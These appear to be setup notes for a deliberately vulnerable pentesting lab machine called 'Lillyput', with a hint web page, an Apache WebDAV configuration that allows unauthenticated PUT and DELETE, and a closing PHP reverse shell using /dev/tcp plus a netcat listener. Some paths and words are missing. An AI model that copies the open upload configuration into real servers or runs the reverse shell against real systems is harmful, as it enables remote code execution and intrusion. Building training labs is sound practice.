
 LIllyput machine --- exploiting using put method


 install ubtuntu server edition ---- https://drive.google.com/file/d/
 1Q5cuQMgvYyNsYBsnmPR_cWh4i2Q2M7KH/edit


 step 1 create a index.html file inside /var/www/html 

Creating a simple HTML website for pentesters with the site name "Lillyput," an ASCII

 meme, and a hint for finding exploits using HTTP methods:

 <!DOCTYPE html>
 <html lang="en">
 <head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Lillyput - Pentesting Playground</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            text-align: center;
        }
        header {
            background-color: #2c3e50;
            color: #ecf0f1;
            padding: 20px;
        }
        h1 {
            font-size: 36px;
        }
        .ascii-art {
            font-family: monospace;
            font-size: 24px;
        }
        .hint {
            margin-top: 20px;
            font-size: 18px;
        }
    </style>
 </head>
 <body>
    <header>
        <h1>Welcome to Lillyput - The Pentesting Playground</h1>
    </header>
    <div class="ascii-art">
        <!-- ASCII art of a keyboard -->
        <pre>
     _   _      _ _
    | | | |    | | |
    | | | |_ __| | | ___  __ _
    | | | | '__| | |/ _ \/ _` |
2/4
    | |_| | |  | | |  __/ (_| |
     \___/|_|  |_|_|\___|\__,_|
        </pre>
    </div>
    <div class="hint">
        <p>Hint: To find and exploit vulnerabilities using HTTP methods, consider researching
 techniques such as HTTP verb tampering and experimenting with methods like GET, POST, PUT,
 DELETE, and others. Always ensure you have proper authorization and permission when pentesting.</
 p>
    </div>
 </body>
 </html>



 step 2 - create a direcotry ---- mkdirk /var/www/html/lillyput 


To configure an Apache web server in Ubuntu to allow HTTP methods like PUT and

 DELETE, you need to modify the server's configuration. Here are the steps to achieve
 this:


 1. Install Apache: If you haven't already installed Apache, you can do so using the
 following command:

 sudo apt update
 sudo apt install apache2

 2. Enable necessary Apache modules: You'll need to enable certain modules for Apache
 to support PUT and DELETE methods. Specifically, you'll need to enable mod_rewrite
 and mod_dav modules.

 sudo a2enmod rewrite
 sudo a2enmod dav
 sudo a2enmod dav_fs

 3. Configure the Apache site: You should create or modify the site configuration
 file for your web server. You can do this by editing the appropriate  file. If you're
 using the default configuration, the file is usually located in .
 For example, to edit the default configuration file, you can use:
 sudo nano /etc/apache2/sites-available/000-default.conf
 Inside the VirtualHost block, you need to add the following lines to enable the PUT
 and DELETE methods:



 <Location /lillyput>
    AllowOverride None
    DAV On
    AuthType None
    Options +Indexes
    <LimitExcept GET POST OPTIONS>
        Require all granted
    </LimitExcept>
 </Location>

 This configuration enables the PUT and DELETE methods in the  directory and its
 subdirectories.

 4. Restart Apache: After making changes to the configuration, you should restart
 Apache to apply the new settings:
 sudo systemctl restart apache2
 File and Directory Permissions:
 Ensure that the  directory and its contents are accessible by the Apache user (usually 
on Ubuntu). Use the following command to set the appropriate permissions:

 sudo chown -R www-data:www-data /var/www/html/lillyput

 Set the directory and file permissions to allow the Apache user to read and execute
 the files:

 sudo chmod -R 755 /var/www/html/lillyput

 5. Test the PUT and DELETE methods:

 You can test the configuration by sending an OPTIONS request to your server using
 the  command:

 curl -X OPTIONS http://192.168.1.10/lillyput

 Install Apache Web Server: Use the following commands to install Apache:

 sudo apt update
 sudo apt install apache2

 Write a PHP Reverse Shell Script: Create a PHP script that establishes a reverse
shell connection to another machine (e.g., your host machine) when executed. This
 script is purely for educational purposes and should not be used for malicious intent.
 An example of a simple PHP reverse shell script:

 <?php
 $ip = 'your-host-ip'; // Your host machine's IP
 $port = your-host-port; // The port you want to use
 exec("/bin/bash -c 'bash -i > /dev/tcp/{$ip}/{$port} 0>&1'");
 ?>
 Run a Listener on Host Machine:
 On your host machine, you'll need to run a listener
 (e.g., 
netcat
 or nc
 ) on the specified port to receive the reverse shell connection:
 nc -lvp your-host-port

